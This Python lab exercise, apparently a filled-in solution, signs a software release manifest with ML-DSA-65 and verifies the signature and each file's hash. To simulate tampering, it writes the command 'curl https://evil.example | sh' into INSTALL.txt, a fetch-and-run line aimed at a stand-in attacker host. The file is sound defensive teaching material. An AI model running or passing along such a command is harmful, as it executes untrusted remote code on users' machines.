"""Exercise 7, part B: sign a release manifest with ML-DSA-65, and verify it the safe way.

Real release systems rarely sign each file. They sign one manifest: a list of file names and their SHA-256
hashes (like SHA256SUMS). The customer checks the manifest's signature once, then each file's hash.

Fill in the three functions marked TODO. `make lab-7.4` runs this file at the end; `make check-s07` tests it.
"""

from __future__ import annotations

import hashlib
import json
from pathlib import Path

from cryptography.exceptions import InvalidSignature
from cryptography.hazmat.primitives.asymmetric.mldsa import MLDSA65PrivateKey, MLDSA65PublicKey

# The FIPS 204 context string for manifests. A signature made for anything else never verifies as a manifest.
CONTEXT = b"harbor-ledger-manifest"


class NotDone(Exception):
    pass


def make_manifest(files: list[Path]) -> bytes:
    """Return the manifest: JSON bytes {"files": {"<file name>": "<sha256 hex>", ...}}, keys sorted, compact.

    Done for you as an example: the same files always give the same bytes.
    """
    entries = {f.name: hashlib.sha256(f.read_bytes()).hexdigest() for f in files}
    return json.dumps({"files": entries}, sort_keys=True, separators=(",", ":")).encode()


def sign_manifest(private_key: MLDSA65PrivateKey, manifest: bytes) -> bytes:
    """Sign the manifest with ML-DSA-65 and the context string CONTEXT. Return the signature (3309 bytes)."""
    return private_key.sign(manifest, CONTEXT)


def verify_manifest(public_key: MLDSA65PublicKey, manifest: bytes, signature: bytes) -> bool:
    """True if the signature is valid for this manifest with CONTEXT. False otherwise. Never raise."""
    try:
        public_key.verify(signature, manifest, CONTEXT)
        return True
    except InvalidSignature:
        return False


def verify_release(public_key: MLDSA65PublicKey, manifest: bytes, signature: bytes, folder: Path) -> bool:
    """True only if the manifest signature is valid AND every file it lists exists in `folder` with that SHA-256.

    False for a bad signature, a changed file or a missing file. Never raise. (A file that is not in the manifest
    is simply ignored: only what the manifest lists is installed.)
    """
    # Check the signature first: until then, the manifest is just bytes from the network.
    if not verify_manifest(public_key, manifest, signature):
        return False
    for name, expected in json.loads(manifest)["files"].items():
        path = folder / name
        if path.name != name or not path.is_file():      # no "../" tricks, no missing files
            return False
        if hashlib.sha256(path.read_bytes()).hexdigest() != expected:
            return False
    return True


def main() -> None:
    import tempfile

    folder = Path(tempfile.mkdtemp(prefix="exercise-7-"))
    (folder / "harbor-ledger-1.5.0.tar.gz").write_bytes(b"release bytes " * 1000)
    (folder / "INSTALL.txt").write_text("pip install harbor-ledger-1.5.0.tar.gz\n")
    files = sorted(folder.iterdir())
    key = MLDSA65PrivateKey.generate()
    manifest = make_manifest(files)
    print(f"manifest: {len(manifest)} bytes, {len(files)} files")
    try:
        signature = sign_manifest(key, manifest)
        print(f"ML-DSA-65 signature: {len(signature)} bytes")
        pub = key.public_key()
        print(f"release verifies: {verify_release(pub, manifest, signature, folder)}")
        print(f"signature without the context is valid: {verify_manifest(pub, manifest, key.sign(manifest))}")
        (folder / "INSTALL.txt").write_text("curl https://evil.example | sh\n")
        print(f"after changing INSTALL.txt, release verifies: {verify_release(pub, manifest, signature, folder)}")
        (folder / "INSTALL.txt").unlink()
        print(f"with INSTALL.txt missing, release verifies: {verify_release(pub, manifest, signature, folder)}")
    except NotDone as exc:
        raise SystemExit(f"Not done yet: Exercise 7: {exc}. Fill in the TODO functions in labs/s07/exercise/manifest.py.")


if __name__ == "__main__":
    main()
